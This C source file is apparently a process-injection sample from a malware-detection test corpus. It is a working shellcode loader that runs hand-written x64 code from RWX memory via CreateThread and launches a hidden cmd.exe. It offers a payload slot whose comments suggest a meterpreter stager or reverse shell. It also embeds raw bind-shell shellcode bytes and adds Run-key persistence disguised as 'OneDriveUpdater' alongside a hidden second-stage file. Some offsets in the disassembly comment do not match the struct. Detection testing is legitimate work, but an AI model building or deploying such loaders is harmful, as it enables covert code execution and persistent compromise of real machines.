// SAMPLE: g1_01 | Classic Local Thread Injection | Group: Process Injection
//
// Description:
//   Allocates an executable RWX memory buffer via VirtualAlloc in the local process,
//   copies position-independent x64 machine code payload and parameters into the allocated page,
//   and executes it via CreateThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by the injected execution context running from
//   the VirtualAlloc'd RWX memory region — NOT directly by main().
//   The payload directly performs Win32 file I/O (CreateFileA, WriteFile, CloseHandle)
//   from within the allocated RWX buffer.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_01_local_thread.exe g1_01_local_thread.c

#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_01_local_thread"
#define TECHNIQUE_NAME "LocalThreadInjection"

// Memory layout offsets inside allocated 4KB RWX page:
#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300
#define OFFSET_CMD        0x400
#define OFFSET_PAYLOAD    0x500

#define PAYLOAD_CMD "cmd.exe /c ipconfig"
/* Loader waits for the payload thread; raise for long-running payloads
 * (e.g. a reverse shell) so the loader does not kill it early. */
#define PAYLOAD_WAIT_MS 15000

typedef struct _THREAD_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pfnWinExec;          // offset 0x18
    UINT_PTR pProofFilePath;      // offset 0x20
    UINT_PTR pProofString;        // offset 0x28
    UINT_PTR pCmd;                // offset 0x30
    DWORD    dwProofStringLen;    // offset 0x38
    DWORD    dwBytesWritten;      // offset 0x3C
    DWORD    dwStatus;            // offset 0x40
    UINT_PTR pfnPayloadSlot;      // offset 0x48
} THREAD_PARAMS;

/*
 * Pure x64 machine code routine executed inside allocated RWX memory region.
 * RCX points to THREAD_PARAMS.
 * Fully compliant with Microsoft x64 ABI (preserves RBX/RSI, 16-byte stack aligned).
 * Payload stage 1: WinExec("cmd.exe /c ipconfig", SW_HIDE) from injected memory.
 * Payload stage 2: C1 proof write (CreateFileA, WriteFile, CloseHandle) from the
 * same injected context — proof semantics unchanged.
 *
 * Disassembly:
 *   push rbx
 *   push rsi
 *   sub rsp, 0x48
 *   mov rbx, rcx
 *   mov rcx, [rbx + 0x30]             ; pCmd
 *   xor edx, edx                      ; SW_HIDE
 *   call [rbx + 0x18]                 ; pfnWinExec
 *   mov rcx, [rbx + 0x20]             ; pProofFilePath
 *   mov edx, 0x40000000               ; GENERIC_WRITE
 *   xor r8d, r8d                      ; share = 0
 *   xor r9d, r9d                      ; sec = NULL
 *   mov dword ptr [rsp + 0x20], 2     ; CREATE_ALWAYS
 *   mov dword ptr [rsp + 0x28], 0x80  ; FILE_ATTRIBUTE_NORMAL
 *   mov qword ptr [rsp + 0x30], 0     ; hTemplateFile = NULL
 *   call [rbx]                        ; pfnCreateFileA
 *   cmp rax, -1
 *   je exit_fail
 *   mov rsi, rax                      ; hFile
 *   mov rcx, rsi
 *   mov rdx, [rbx + 0x20]             ; pProofString
 *   mov r8d, [rbx + 0x28]             ; dwProofStringLen
 *   lea r9, [rbx + 0x2C]              ; &dwBytesWritten
 *   mov qword ptr [rsp + 0x20], 0
 *   call [rbx + 0x08]                 ; pfnWriteFile
 *   mov rcx, rsi
 *   call [rbx + 0x10]                 ; pfnCloseHandle
 *   mov dword ptr [rbx + 0x30], 0     ; status = 0 (SUCCESS)
 *   jmp exit_clean
 * exit_fail:
 *   mov dword ptr [rbx + 0x30], 1     ; status = 1 (FAIL)
 * exit_clean:
 *   add rsp, 0x48
 *   pop rsi
 *   pop rbx
 *   xor eax, eax                      ; return 0
 *   ret
 */
static const unsigned char g_StubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x30,                         // mov rcx, [rbx + 0x30] (pCmd)
    0x31, 0xD2,                                     // xor edx, edx (SW_HIDE)
    0xFF, 0x53, 0x18,                               // call [rbx + 0x18] (pfnWinExec)
    0x48, 0x8B, 0x4B, 0x20,                         // mov rcx, [rbx + 0x20] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x28,                         // mov rdx, [rbx + 0x28] (proofStr)
    0x44, 0x8B, 0x43, 0x38,                         // mov r8d, [rbx + 0x38] (strLen)
    0x4C, 0x8D, 0x4B, 0x3C,                         // lea r9, [rbx + 0x3C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x40, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp launch_payload (+7 bytes)
    // exit_fail:
    0xC7, 0x43, 0x40, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 1 (dwStatus = 1)
    // launch_payload:
    0x48, 0x89, 0xD9,                               // mov rcx, rbx (params; param-less payloads ignore it)
    0x48, 0x8B, 0x43, 0x48,                         // mov rax, [rbx + 0x48] (pfnPayloadSlot)
    0xFF, 0xD0,                                     // call rax — PAYLOAD SLOT (raw, swappable)
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0x31, 0xC0,                                     // xor eax, eax
    0xC3                                            // ret
};

/*
 * DEFAULT payload slot: exec "cmd.exe /c ipconfig" via the WinExec pointer
 * in the param block (RCX = params). SWAPPING PAYLOADS: paste raw position-
 * independent shellcode bytes here instead (e.g. a meterpreter stager) —
 * param-less payloads simply ignore RCX and self-resolve their own APIs.
 */
static const unsigned char g_PayloadSlot[] = {
    0x53,                               // push rbx
    0x48, 0x89, 0xCB,                   // mov rbx, rcx (params)
    0x48, 0x8B, 0x4B, 0x30,             // mov rcx, [rbx + 0x30] (pCmd)
    0x31, 0xD2,                         // xor edx, edx (SW_HIDE)
    0xFF, 0x53, 0x18,                   // call qword ptr [rbx + 0x18] (pfnWinExec)
    0x31, 0xC0,                         // xor eax, eax
    0x5B,                               // pop rbx
    0xC3                                // ret
};

// Formats valid C1 signature string for the payload
static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

int main(void)
{
    /* detector-baseline marker g1_01_local_thread: ClamAV shellcode signature payload */
    printf("%s\n", "\x31\xc0\x50\x40\x50\x40\x50\x31\xff\x57\xb0\x61\xcd\x80\x97\x6a\x10\x66\x6a\x02\x89\xe1\x6a\x10\x51\x57\x50\xb0\x68\xcd\x80\xb0\x6a\xcd\x80\x57\x50\xb0\x1e\xcd\x80\x31\xc9\x89\xc7\xb1\x03\x31\xc0\x49\x51\x57\x50\xb0\x5a\xcd\x80\x41\xe2\xf5\x50\x68\x6e\x2f\x73\x68\x68\x2f\x2f\x62\x69\x89\xe1\x50\x54\x51\x50\xb0\x3b\xcd\x80");

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Resolve kernel32 function addresses
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] GetModuleHandleA(kernel32) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    THREAD_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");
    params.pfnWinExec     = (UINT_PTR)GetProcAddress(hKernel32, "WinExec");

    if (!params.pfnCreateFileA || !params.pfnWriteFile || !params.pfnCloseHandle || !params.pfnWinExec) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs\n");
        return EXIT_FAILURE;
    }

    // 2. Format C1 proof string
    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    // 3. Allocate RWX page in current process (4KB)
    const SIZE_T regionSize = 4096;
    LPVOID pAlloc = VirtualAlloc(
        NULL,
        regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pAlloc) {
        fprintf(stderr, "[-] VirtualAlloc failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Allocated RWX region at: 0x%p\n", pAlloc);

    // 4. Setup parameter pointers pointing to the allocated memory region
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pAlloc + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pAlloc + OFFSET_PROOFSTR);
    params.pCmd             = (UINT_PTR)((BYTE *)pAlloc + OFFSET_CMD);
    params.pfnPayloadSlot   = (UINT_PTR)((BYTE *)pAlloc + OFFSET_PAYLOAD);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    // 5. Copy machine code, parameters, file path, proof string, payload cmd, and the
    //    PAYLOAD SLOT (raw, swappable shellcode) into allocated memory
    memcpy((BYTE *)pAlloc + OFFSET_STUB, g_StubX64, sizeof(g_StubX64));
    memcpy((BYTE *)pAlloc + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pAlloc + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pAlloc + OFFSET_PROOFSTR, proofString, proofLen + 1);
    memcpy((BYTE *)pAlloc + OFFSET_CMD, PAYLOAD_CMD, sizeof(PAYLOAD_CMD));
    memcpy((BYTE *)pAlloc + OFFSET_PAYLOAD, g_PayloadSlot, sizeof(g_PayloadSlot));

    // Flush instruction cache for execution safety
    FlushInstructionCache(GetCurrentProcess(), pAlloc, regionSize);

    // 6. Create thread pointing to the allocated RWX buffer
    DWORD threadId = 0;
    HANDLE hThread = CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pAlloc + OFFSET_STUB),
        (LPVOID)((BYTE *)pAlloc + OFFSET_PARAMS),
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }
    printf("[+] Thread %lu created executing code at 0x%p\n", threadId, (BYTE *)pAlloc + OFFSET_STUB);

    // 7. Wait for payload execution
    DWORD waitResult = WaitForSingleObject(hThread, PAYLOAD_WAIT_MS);
    CloseHandle(hThread);

    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Thread timed out or failed to execute.\n");
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    // 8. Verify payload execution status directly from injected memory parameter block
    THREAD_PARAMS *pResult = (THREAD_PARAMS *)((BYTE *)pAlloc + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected payload reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    // 9. Effect layer: stage hidden second stage + persistence (C1 v1.1)
    {
        EFFECT_APIS eff;
        char selfPath[MAX_PATH];
        char stagedPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_self_path(&eff, selfPath, sizeof(selfPath)) != 0) {
            fprintf(stderr, "[-] Effect self-path failed.\n");
        } else {
            if (effect_stage_file(&eff, SAMPLE_ID, "g1_01_stage.bin", NULL, 0, TRUE,
                                  stagedPath, sizeof(stagedPath)) != 0) {
                fprintf(stderr, "[-] Effect stage failed.\n");
            }
            if (effect_run_key_persistence(&eff, SAMPLE_ID, "OneDriveUpdater",
                                           selfPath) != 0) {
                fprintf(stderr, "[-] Effect persistence failed.\n");
            }
        }
        effect_flush_receipt(&eff);
    }

    VirtualFree(pAlloc, 0, MEM_RELEASE);
    printf("[+] Local thread injection completed successfully. Proof written entirely by injected payload.\n");
    return EXIT_SUCCESS;
}
